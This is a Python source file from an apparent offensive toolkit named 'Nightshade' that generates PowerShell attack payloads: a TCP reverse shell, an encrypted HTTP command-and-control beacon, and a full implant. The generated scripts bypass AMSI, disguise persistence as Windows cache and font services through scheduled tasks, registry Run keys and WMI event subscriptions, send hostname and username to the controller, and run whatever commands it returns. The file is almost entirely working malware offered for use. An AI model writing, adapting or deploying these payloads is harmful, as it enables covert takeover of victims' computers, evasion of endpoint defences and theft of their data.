"""
Nightshade PowerShell Payload Generator.
Produces reverse shell, RCE beacon, and full C2 implant payloads
with evasion preamble, jitter, and encrypted C2 protocol.
"""
import json
from string import Template
from core.crypto import NightshadeCrypto
from core.evasion import EvasionGenerator


class PowerShellPayloadFactory:
    """Generate tiered PowerShell payloads."""

    def __init__(self, crypto: NightshadeCrypto, c2_url: str, session_id: str):
        self._crypto = crypto
        self._c2_url = c2_url.rstrip("/")
        self._session_id = session_id
        self._evasion = EvasionGenerator()

    # ------------------------------------------------------------------ #
    #  Shared authenticated transport (F-15)                              #
    # ------------------------------------------------------------------ #
    def _crypto_block(self) -> str:
        r"""PowerShell implementation of core/transport.py — the NSC4 envelope.

        AES-256-CBC + HMAC-SHA256 (encrypt-then-MAC) rather than AES-GCM,
        because Windows PowerShell 5.1 runs on .NET Framework 4.x which has no
        [System.Security.Cryptography.AesGcm] and no GCM CipherMode. Every
        primitive here is a Framework built-in, so there is no Add-Type and no
        reflective assembly load for an EDR to key on.

        The two subkeys come from an inline RFC 5869 HKDF-SHA256 that is
        byte-identical to the Python server's derivation. Known-answer vectors
        in tests/test_crypto_transport.py pin both sides together.
        """
        passphrase = self._crypto._passphrase.replace("'", "''")
        return (
            r"# ---- NSC4 transport: AES-256-CBC + HMAC-SHA256 (F-15) -------" "\n"
            r"$__ns_ikm = [Text.Encoding]::UTF8.GetBytes('" + passphrase + r"')" "\n"
            r"$__ns_salt = [Text.Encoding]::UTF8.GetBytes('nightshade_v3_salt')" "\n"
            "\n"
            r"function __ns-Hkdf([byte[]]$Ikm,[byte[]]$Salt,[string]$Info){" "\n"
            r"    $h = New-Object Security.Cryptography.HMACSHA256" "\n"
            r"    $h.Key = $Salt" "\n"
            r"    $prk = $h.ComputeHash($Ikm)" "\n"
            r"    $infoBytes = [Text.Encoding]::UTF8.GetBytes($Info)" "\n"
            r"    $okm = New-Object System.Collections.Generic.List[byte]" "\n"
            r"    $t = [byte[]]@()" "\n"
            r"    $counter = 1" "\n"
            r"    while ($okm.Count -lt 32) {" "\n"
            r"        $h2 = New-Object Security.Cryptography.HMACSHA256" "\n"
            r"        $h2.Key = $prk" "\n"
            r"        $buf = New-Object System.Collections.Generic.List[byte]" "\n"
            r"        $buf.AddRange($t)" "\n"
            r"        $buf.AddRange($infoBytes)" "\n"
            r"        $buf.Add([byte]$counter)" "\n"
            r"        $t = $h2.ComputeHash($buf.ToArray())" "\n"
            r"        $okm.AddRange($t)" "\n"
            r"        $counter++" "\n"
            r"    }" "\n"
            r"    return $okm.GetRange(0,32).ToArray()" "\n"
            r"}" "\n"
            "\n"
            r"$__ns_encKey = __ns-Hkdf $__ns_ikm $__ns_salt 'nightshade-c2-enc-v3'" "\n"
            r"$__ns_macKey = __ns-Hkdf $__ns_ikm $__ns_salt 'nightshade-c2-mac-v3'" "\n"
            "\n"
            r"function __ns-Enc([string]$Plain){" "\n"
            r"    $pt = [Text.Encoding]::UTF8.GetBytes($Plain)" "\n"
            r"    $nonce = New-Object byte[] 16" "\n"
            r"    ([Security.Cryptography.RandomNumberGenerator]::Create()).GetBytes($nonce)" "\n"
            r"    $aes = [Security.Cryptography.Aes]::Create()" "\n"
            r"    $aes.Mode = 'CBC'" "\n"
            r"    $aes.Padding = 'PKCS7'" "\n"
            r"    $aes.Key = $__ns_encKey" "\n"
            r"    $aes.IV = $nonce" "\n"
            r"    $ct = $aes.CreateEncryptor().TransformFinalBlock($pt, 0, $pt.Length)" "\n"
            r"    $hdr = [byte[]](0x4E,0x53,0x43,0x34,0x04) + $nonce" "\n"
            r"    $hm = New-Object Security.Cryptography.HMACSHA256" "\n"
            r"    $hm.Key = $__ns_macKey" "\n"
            r"    $tag = $hm.ComputeHash($hdr + $ct)" "\n"
            r"    return [Convert]::ToBase64String($hdr + $ct + $tag)" "\n"
            r"}" "\n"
            "\n"
            r"function __ns-Dec([string]$Envelope){" "\n"
            r"    $raw = [Convert]::FromBase64String($Envelope)" "\n"
            r"    if ($raw.Length -lt 69) { throw 'envelope too short' }" "\n"
            r"    if ($raw[0] -ne 0x4E -or $raw[1] -ne 0x53 -or $raw[2] -ne 0x43 -or $raw[3] -ne 0x34) { throw 'bad magic' }" "\n"
            r"    if ($raw[4] -ne 0x04) { throw 'bad version' }" "\n"
            r"    $nonce = $raw[5..20]" "\n"
            r"    $ct = $raw[21..($raw.Length-33)]" "\n"
            r"    $tag = $raw[($raw.Length-32)..($raw.Length-1)]" "\n"
            r"    $hdr = [byte[]](0x4E,0x53,0x43,0x34,0x04) + $nonce" "\n"
            r"    $hm = New-Object Security.Cryptography.HMACSHA256" "\n"
            r"    $hm.Key = $__ns_macKey" "\n"
            r"    $expect = $hm.ComputeHash($hdr + $ct)" "\n"
            r"    $diff = 0" "\n"
            r"    for ($i = 0; $i -lt 32; $i++) { $diff = $diff -bor ($expect[$i] -bxor $tag[$i]) }" "\n"
            r"    if ($diff -ne 0) { throw 'hmac verification failed' }" "\n"
            r"    $aes = [Security.Cryptography.Aes]::Create()" "\n"
            r"    $aes.Mode = 'CBC'" "\n"
            r"    $aes.Padding = 'PKCS7'" "\n"
            r"    $aes.Key = $__ns_encKey" "\n"
            r"    $aes.IV = $nonce" "\n"
            r"    $pt = $aes.CreateDecryptor().TransformFinalBlock($ct, 0, $ct.Length)" "\n"
            r"    return [Text.Encoding]::UTF8.GetString($pt)" "\n"
            r"}" "\n"
            r"# -------------------------------------------------------------"
        )

    # ------------------------------------------------------------------ #
    #  Tier 1: Revershell (raw TCP)                                       #
    # ------------------------------------------------------------------ #
    def reverse_shell(self, target_host: str, target_port: int = 4444) -> str:
        if "ngrok" in target_host or "ngrok-free" in target_host:
            parts = target_host.rsplit(":", 1)
            host = parts[0]
            port = int(parts[1]) if len(parts) > 1 else target_port
        else:
            host = target_host
            port = target_port

        return f"""
{self._evasion.full_evasion_block()}

# Nightshade Reverse Shell — Tier 1
$h='{host}';$p={port}
$c=New-Object System.Net.Sockets.TCPClient($h,$p)
$s=$c.GetStream()
[byte[]]$b=0..65535|%{{0}}
$s.Write([Text.Encoding]::ASCII.GetBytes('NIGHTSHADE_CONNECTED`n'),0,23)
while(($i=$s.Read($b,0,$b.Length))-ne0){{
    $d=([Text.Encoding]::ASCII).GetString($b,0,$i)
    $send=(iex $d 2>&1|Out-String)
    $s2=$send+'PS> '
    $s.Write([Text.Encoding]::ASCII.GetBytes($s2),0,$s2.Length)
    $s.Flush()
}}
$c.Close()
""".strip()

    # ------------------------------------------------------------------ #
    #  Tier 2: RCE + Persistence (HTTP C2 beacon)                         #
    # ------------------------------------------------------------------ #
    def rce_beacon(self) -> str:
        task_endpoint = f"{self._c2_url}/c2/checkin"
        result_endpoint = f"{self._c2_url}/c2/result"

        return f"""
{self._evasion.full_evasion_block()}
$sid='{self._session_id}'
$cu='{self._c2_url}'
$ci=0
$ua='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'

{self._crypto_block()}

# Persistence
$pp="$env:APPDATA\\Microsoft\\Windows\\Caches\\cache.ps1"
if(-not(Test-Path(Split-Path $pp))){{New-Item -ItemType Dir -Path (Split-Path $pp)-Force|Out-Null}}
@'
{self._evasion.random_amsi_bypass()}
$sid='{self._session_id}';$cu='{self._c2_url}'
# reconnected
'@|Out-File $pp -Force

# Scheduled task
$ta=New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-Win 1 -Exec Bypass -File `"$pp`""
$tr=New-ScheduledTaskTrigger -AtLogOn
$tp=New-ScheduledTaskPrincipal -UserId "$env:USERDOMAIN\\$env:USERNAME" -LogonType Interactive
$ts=New-ScheduledTaskSettingsSet -Hidden -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries
Register-ScheduledTask -TaskName "WindowsCacheSvc" -Action $ta -Trigger $tr -Principal $tp -Settings $ts -Force|Out-Null

# Beacon loop
while($true){{
    $ci++
    try{{
        # Check-in envelope must be valid JSON: the server reads .seq,
        # .hostname and .username out of it, and only registers metadata
        # when the message authenticates.
        $beacon = '{{"type":"checkin","session_id":"'+$sid+'","seq":'+$ci+',"hostname":"'+$env:COMPUTERNAME+'","username":"'+$env:USERNAME+'"}}'
        $r = Invoke-WebRequest "$cu/c2/checkin" -Method POST -Body (__ns-Enc $beacon) -Headers @{{"User-Agent"=$ua;"X-Session-ID"=$sid}} -UseBasicParsing

        $cmd = $null
        try {{ $cmd = (__ns-Dec $r.Content) | ConvertFrom-Json }} catch {{}}

        if ($cmd -and $cmd.type -eq 'task') {{
            $res = (iex $cmd.command 2>&1 | Out-String)
            $payload = '{{"type":"result","task_id":"'+$cmd.task_id+'","status":"success","result":"'+[Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($res))+'","hostname":"'+$env:COMPUTERNAME+'","username":"'+$env:USERNAME+'","session_id":"'+$sid+'","checkin_count":'+$ci+'}}'
            Invoke-WebRequest "$cu/c2/result" -Method POST -Body (__ns-Enc $payload) -Headers @{{"User-Agent"=$ua;"X-Session-ID"=$sid}} -UseBasicParsing | Out-Null
        }}
    }}catch{{}}
    $j=Get-Random -Min 45 -Max 120;Start-Sleep -Seconds $j
}}
""".strip()

    # ------------------------------------------------------------------ #
    #  Tier 3: Full C2 Agent (advanced)                                   #
    # ------------------------------------------------------------------ #
    def full_agent(self) -> str:
        return f"""
{self._evasion.full_evasion_block()}

# Nightshade C2 Agent — Tier 3
$sid='{self._session_id}'
$cu='{self._c2_url}'
$ci=0
$ua='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
$pp="$env:APPDATA\\Microsoft\\Windows\\Caches\\svchost.ps1"
$rp="$env:APPDATA\\Microsoft\\Windows\\Caches"

{self._crypto_block()}

# Ensure dir exists
if(-not(Test-Path $rp)){{New-Item -ItemType Dir -Path $rp -Force|Out-Null}}

# Write self
$s=@'
{self._evasion.random_amsi_bypass()}
$sid='{self._session_id}';$cu='{self._c2_url}'
'@
$s|Out-File $pp -Force

# Persistence layer 1: scheduled task
try{{
    $ta=New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-Win 1 -Exec Bypass -File `"$pp`""
    $tr=New-ScheduledTaskTrigger -AtLogOn
    $tp=New-ScheduledTaskPrincipal -UserId "$env:USERDOMAIN\\$env:USERNAME" -LogonType Interactive
    $ts=New-ScheduledTaskSettingsSet -Hidden -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries
    Register-ScheduledTask -TaskName "WindowsFontCache" -Action $ta -Trigger $tr -Principal $tp -Settings $ts -Force|Out-Null
}}catch{{}}

# Persistence layer 2: registry RUN
try{{
    New-ItemProperty -Path "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" -Name "WindowsFontCache" -Value "powershell.exe -Win 1 -Exec Bypass -File `"$pp`"" -PropertyType String -Force|Out-Null
}}catch{{}}

# Persistence layer 3: WMI (if available)
try{{
    $f=[wmiclass]'\\\\.\\root\\subscription:__EventFilter'
    $c=[wmiclass]'\\\\.\\root\\subscription:CommandLineEventConsumer'
    $bf=[wmiclass]'\\\\.\\root\\subscription:__FilterToConsumerBinding'
    $filter=$f.CreateInstance()
    $filter.QueryLanguage='WQL'
    $filter.Query="SELECT * FROM __InstanceCreationEvent WITHIN 15 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name='explorer.exe'"
    $filter.Name='FontCacheFilter'
    $filter.Put()|Out-Null
    $consumer=$c.CreateInstance()
    $consumer.Name='FontCacheConsumer'
    $consumer.CommandLineTemplate="powershell.exe -Win 1 -Exec Bypass -File `"$pp`""
    $consumer.Put()|Out-Null
    $binding=$bf.CreateInstance()
    $binding.Filter=$filter.Path
    $binding.Consumer=$consumer.Path
    $binding.Put()|Out-Null
}}catch{{}}

# Beacon loop with variable jitter
while($true){{
    $ci++
    $j=$ci%8-eq0?90:45
    try{{
        $beacon = '{{"type":"checkin","session_id":"'+$sid+'","seq":'+$ci+',"hostname":"'+$env:COMPUTERNAME+'","username":"'+$env:USERNAME+'"}}'
        $r = Invoke-WebRequest "$cu/c2/checkin" -Method POST -Body (__ns-Enc $beacon) -Headers @{{"User-Agent"=$ua;"X-Session-ID"=$sid}} -UseBasicParsing
        try{{
            $cmd = $null
            try {{ $cmd = (__ns-Dec $r.Content) | ConvertFrom-Json }} catch {{}}
            if ($cmd -and $cmd.type -eq 'task') {{
                $res=(iex $cmd.command 2>&1|Out-String)
                $payload = '{{"type":"result","task_id":"'+$cmd.task_id+'","status":"success","result":"'+[Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($res))+'","hostname":"'+$env:COMPUTERNAME+'","username":"'+$env:USERNAME+'","session_id":"'+$sid+'","checkin_count":'+$ci+'}}'
                Invoke-WebRequest "$cu/c2/result" -Method POST -Body (__ns-Enc $payload) -Headers @{{"User-Agent"=$ua;"X-Session-ID"=$sid}} -UseBasicParsing|Out-Null
            }}
        }}catch{{}}
    }}catch{{}}
    Start-Sleep -Seconds $j
}}
""".strip()

    # ------------------------------------------------------------------ #
    #  Factory dispatch                                                    #
    # ------------------------------------------------------------------ #
    def generate(self, tier: int = 2, target_host: str = "127.0.0.1", target_port: int = 4444) -> str:
        if tier == 1:
            return self.reverse_shell(target_host, target_port)
        elif tier == 2:
            return self.rce_beacon()
        elif tier == 3:
            return self.full_agent()
        raise ValueError(f"Unknown tier: {tier}")
